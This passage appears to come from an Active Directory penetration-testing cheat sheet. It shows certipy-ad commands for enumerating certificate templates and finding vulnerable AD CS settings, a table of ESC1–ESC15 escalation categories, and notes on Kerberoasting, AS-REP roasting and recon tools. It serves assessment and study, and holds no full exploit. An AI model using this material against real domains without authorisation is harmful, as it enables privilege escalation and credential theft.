-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" \
-ca "CORP-CA" \
-list-templates

# -------------------- CERTIFICATE TEMPLATE --------------------

# Display template command options
certipy-ad template -h

# Retrieve and save a certificate template configuration
certipy-ad template \
-u "$USER@$DOMAIN" -p "$PASS" \
-dc-ip "$DC" \
-template "User" \
-save-configuration user-template.json


# -------------------- OFFLINE AD CS ANALYSIS --------------------

# Display parse options
certipy-ad parse -h

# Analyze an exported AD CS registry configuration
certipy-ad parse configuration.reg

# Analyze an exported configuration and identify vulnerable settings
certipy-ad parse configuration.reg -vulnerable


# -------------------- CERTIFICATE FILE INSPECTION --------------------

# Display certificate command options
certipy-ad cert -h

# Display certificate-related information
# Consult the installed version's help for supported input options.


# -------------------- AUTHENTICATION OPTIONS --------------------

# Display certificate authentication options
certipy-ad auth -h

# Display certificate request options
certipy-ad req -h

# Display account management options
certipy-ad account -h

# Display Shadow Credentials options
certipy-ad shadow -h

# Display relay options
certipy-ad relay -h

# Display certificate forging options
certipy-ad forge -h

AD CS vulnerabilities and concepts to understand:
Technique	Description
ESC1	Certificate template allows dangerous enrolment and subject specification
ESC2	Template allows broadly usable certificate purposes
ESC3	Certificate request agent misconfiguration
ESC4	Dangerous permissions over certificate templates
ESC6	CA configuration allows dangerous subject alternative name handling
ESC7	Dangerous Certificate Authority permissions
ESC8	NTLM relay against AD CS web enrollment
ESC9	Weak certificate mapping security configuration
ESC10	Weak certificate mapping configuration through registry settings
ESC11	NTLM relay against the CA RPC interface
ESC13	Certificate issuance policy misconfiguration
ESC15	Vulnerable certificate template schema configuration
These are vulnerability categories, not commands. Their applicability depends on the AD CS configuration and Certipy version.

# Useful AD assessment tools to add to your toolkit
Tool	Main use
Impacket	Protocol interaction, Kerberos and LDAP
BloodyAD	LDAP enumeration and AD object operations
SharpHound	BloodHound data collection
PowerView	AD reconnaissance
PowerMad	Computer account operations
Kerbrute	Kerberos username enumeration
TargetedKerberoast	Targeted Kerberos assessment
NetExec	Network and domain enumeration
Windapsearch	LDAP-based AD enumeration
LDAP and RPC utilities	Directory and RPC queries
Certipy	AD Certificate Services assessment
Rubeus	Kerberos ticket inspection and auditing
enum4linux-ng	SMB/RPC enumeration


# Important notes for your cheat sheet
A few things worth remembering:
1. Kerberoasting: GetUserSPNs.py and PowerView's SPN enumeration help identify service accounts with SPNs.
2. AS-REP Roasting: GetNPUsers.py and PowerView's -PreauthNotRequired help identify accounts without Kerberos preauthentication.
3. BloodHound: SharpHound collects data; BloodHound analyzes relationships and potential attack paths.
4. PowerView: Primarily useful for Windows-based AD reconnaissance.
5. BloodyAD: Particularly useful when you need to interact directly with LDAP from Linux.
6. NetExec: A convenient tool for checking several network protocols and enumerating domain information.
7. LDAPsearch: Gives you direct control over LDAP filters and returned attributes.
8. Powermad: Focuses on computer accounts rather than general AD enumeration.
